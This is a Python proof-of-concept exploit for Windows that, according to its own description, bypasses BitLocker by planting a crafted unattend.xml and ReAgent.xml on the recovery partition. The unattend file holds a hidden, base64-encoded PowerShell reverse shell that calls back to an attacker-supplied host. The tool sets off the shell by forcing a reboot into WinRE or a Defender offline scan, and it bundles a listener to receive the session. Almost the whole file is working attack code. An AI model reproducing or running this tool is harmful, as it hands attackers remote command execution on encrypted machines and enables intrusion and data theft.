import os
import re
import sys
import base64
import ctypes
import socket
import argparse
import subprocess
import threading

if sys.platform != "win32":
    raise OSError("This POC is designed for Windows only")

REAGENT_XML = r'''<?xml version='1.0' encoding='utf-8'?>
<WindowsRE version="2.0">
  <WinreBCD id="{803eb3ff-64b4-11f1-a386-d6f5994112ba}"/>
  <WinreLocation path="\Recovery\WindowsRE" id="0" offset="0" guid="{00000000-0000-0000-0000-000000000000}"/>
  <ImageLocation path="" id="0" offset="0" guid="{00000000-0000-0000-0000-000000000000}"/>
  <PBRImageLocation path="" id="0" offset="0" guid="{00000000-0000-0000-0000-000000000000}" index="0"/>
  <PBRCustomImageLocation path="" id="0" offset="0" guid="{00000000-0000-0000-0000-000000000000}" index="0"/>
  <InstallState state="1"/>
  <OsInstallAvailable state="0"/>
  <CustomImageAvailable state="0"/>
  <IsAutoRepairOn state="1"/>
  <WinREStaged state="0"/>
  <OperationParam path="\ProgramData\Microsoft\Windows Defender\Offline Scanner\OfflineScannerShell.exe &lt;-Threshold -AutoScan -Inbox -UpdateSigs -ConsoleUi  &gt;"/>
  <OperationPermanent state="0"/>
  <OsBuildVersion path="26100.1.amd64fre.ge_release.240331-1435"/>
  <OemTool state="0"/>
  <IsServer state="0"/>
  <DownlevelWinreLocation path="" id="0" offset="0" guid="{00000000-0000-0000-0000-000000000000}"/>
  <IsWimBoot state="0"/>
  <NarratorScheduled state="0"/>
  <ScheduledOperation state="15"/>
</WindowsRE>'''


def run(cmd, capture=True):
    return subprocess.run(cmd, shell=True, capture_output=capture, text=True,
                          encoding="utf-8", errors="ignore")


def is_admin():
    try:
        return ctypes.windll.shell32.IsUserAnAdmin()
    except Exception:
        return False


def build_unattend(lhost, lport):
    ps_payload = (
        "$ErrorActionPreference='SilentlyContinue';"
        "$c=$null;"
        "while($c -eq $null){"
        "  try{$c=New-Object System.Net.Sockets.TCPClient('%s',%s)}catch{Start-Sleep -s 5}}"
        "$s=$c.GetStream();"
        "[byte[]]$b=0..65535|%%{0};"
        "while(($i=$s.Read($b,0,$b.Length)) -ne 0){"
        "  $d=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($b,0,$i);"
        "  $o=(iex $d 2>&1 | Out-String);"
        "  $p=$o+'PS '+(pwd).Path+'> ';"
        "  $sbt=([text.encoding]::ASCII).GetBytes($p);"
        "  $s.Write($sbt,0,$sbt.Length);"
        "  $s.Flush()"
        "}"
        ";$c.Close()"
    ) % (lhost, lport)

    encoded = base64.b64encode(ps_payload.encode("utf-16-le")).decode("ascii")

    write_cmd = (
        'cmd.exe /c (echo powershell.exe -nop -w hidden -enc {encoded}) >X:\\rev.cmd'
    ).format(encoded=encoded)

    xml = r'''<?xml version="1.0" encoding="utf-8"?>
<unattend xmlns="urn:schemas-microsoft-com:unattend" xmlns:wcm="http://schemas.microsoft.com/WMIConfig/2002/State">
	<settings pass="offlineServicing"></settings>
	<settings pass="windowsPE">
		<component name="Microsoft-Windows-Setup" processorArchitecture="amd64" publicKeyToken="31bf3856ad364e35" language="neutral" versionScope="nonSxS">
			<RunSynchronous>
				<RunSynchronousCommand wcm:action="add">
					<Order>1</Order>
					<Path>{write_cmd}</Path>
				</RunSynchronousCommand>
				<RunSynchronousCommand wcm:action="add">
					<Order>2</Order>
					<Path>cmd.exe /c X:\\rev.cmd</Path>
				</RunSynchronousCommand>
			</RunSynchronous>
		</component>
	</settings>
	<settings pass="generalize"></settings>
	<settings pass="specialize"></settings>
	<settings pass="auditSystem"></settings>
	<settings pass="auditUser"></settings>
	<settings pass="oobeSystem"></settings>
</unattend>'''.format(write_cmd=write_cmd)
    return xml


def get_recovery_partition():
    out = run("echo list disk | diskpart").stdout
    disks = re.findall(r"Disk (\d+)\s+", out)
    script = ""
    for d in disks:
        script += f"select disk {d}\nlist partition\n"
    out = run(f"echo {script} | diskpart").stdout
    current_disk = None
    candidates = []
    for line in out.splitlines():
        m = re.match(r"Disk (\d+) is now the selected disk\.", line)
        if m:
            current_disk = int(m.group(1))
            continue
        m = re.match(r"\*?\s*Partition (\d+)\s+(\w+)\s+(\d+)\s+(\d+)\s+(\d+)\s+(\w+)", line)
        if m and current_disk is not None:
            pnum, ptype, size = int(m.group(1)), m.group(2), int(m.group(4))
            if ptype in ("Recovery", "Primary") and 300 <= size <= 1024:
                candidates.append((current_disk, pnum))
    if not candidates:
        raise RuntimeError("Unable to detect recovery partition")
    return candidates[0]


def assign_letter(disk, part):
    for drv in "ZYXWVUTSRQPONMLKJIHGFEDCBA":
        if not os.path.exists(f"{drv}:\\"):
            script = f"select disk {disk}\nselect partition {part}\nassign letter={drv}\n"
            run(f"echo {script} | diskpart")
            if os.path.exists(f"{drv}:\\"):
                return drv
    raise RuntimeError("No free drive letters available")


def deploy(lhost, lport, recover_letter=None):
    if recover_letter:
        target_root = f"{recover_letter}:\\"
    else:
        disk, part = get_recovery_partition()
        print(f"[*] Recovery partition detected: Disk {disk}, Partition {part}")
        letter = assign_letter(disk, part)
        print(f"[*] Assigned temporary drive letter: {letter}:")
        target_root = f"{letter}:\\"

    unattend_path = os.path.join(target_root, "unattend.xml")
    reagent_dir = os.path.join(target_root, "Recovery", "WindowsRE")
    reagent_path = os.path.join(reagent_dir, "ReAgent.xml")

    os.makedirs(reagent_dir, exist_ok=True)
    with open(unattend_path, "w", encoding="utf-8") as f:
        f.write(build_unattend(lhost, lport))
    with open(reagent_path, "w", encoding="utf-8") as f:
        f.write(REAGENT_XML)
    print(f"[+] Written {unattend_path}")
    print(f"[+] Written {reagent_path}")
    return target_root


def trigger_winre_reboot():
    print("[*] Rebooting into WinRE in 5 seconds...")
    run("shutdown /r /o /f /t 5", capture=False)


def trigger_defender_offline_scan():
    mpcmdrun = os.path.expandvars(r"%ProgramFiles%\Windows Defender\MpCmdRun.exe")
    if not os.path.exists(mpcmdrun):
        mpcmdrun = os.path.expandvars(r"%ProgramFiles(x86)%\Windows Defender\MpCmdRun.exe")
    if os.path.exists(mpcmdrun):
        print(f"[*] Starting Defender Offline Scan: {mpcmdrun}")
        run(f'"{mpcmdrun}" -Scan -ScanType 4', capture=False)
    else:
        print("[!] MpCmdRun.exe not found; use --reboot")


def listener(lhost, lport):
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.bind((lhost, lport))
    s.listen(1)
    print(f"[*] Listener bound to {lhost}:{lport}. Waiting for session...")
    conn, addr = s.accept()
    print(f"[+] Connection from {addr[0]}:{addr[1]}")

    def recv_loop():
        while True:
            try:
                data = conn.recv(65535)
                if not data:
                    break
                sys.stdout.write(data.decode("utf-8", errors="ignore"))
                sys.stdout.flush()
            except Exception:
                break

    t = threading.Thread(target=recv_loop, daemon=True)
    t.start()

    try:
        while True:
            cmd = input()
            if cmd.strip().lower() in ("exit", "quit"):
                conn.send(b"exit\n")
                break
            conn.send((cmd + "\n").encode("utf-8"))
    except KeyboardInterrupt:
        conn.send(b"exit\n")
    finally:
        conn.close()
        s.close()


def main():
    parser = argparse.ArgumentParser(description="GreatXML BitLocker bypass + reverse shell POC")
    parser.add_argument("--lhost", help="Attacker IP for reverse shell")
    parser.add_argument("--lport", type=int, default=4444, help="Attacker port (default: 4444)")
    parser.add_argument("--letter", help="Force a drive letter for the recovery partition")
    parser.add_argument("--reboot", action="store_true", help="Reboot into WinRE after deployment")
    parser.add_argument("--scan", action="store_true", help="Trigger Defender Offline Scan after deployment")
    parser.add_argument("--listen", action="store_true", help="Start listener instead of deploying")
    args = parser.parse_args()

    if args.listen:
        if not args.lhost:
            args.lhost = "0.0.0.0"
        listener(args.lhost, args.lport)
        return

    if not is_admin():
        print("[!] Administrator privileges required.")
        sys.exit(1)

    if not args.lhost:
        print("[!] Specify --lhost for reverse shell")
        sys.exit(1)

    deploy(args.lhost, args.lport, args.letter)

    if args.scan:
        trigger_defender_offline_scan()
    elif args.reboot:
        trigger_winre_reboot()
    else:
        print("[*] Deployment complete. Use --scan or --reboot to trigger the shell.")


if __name__ == "__main__":
    main()
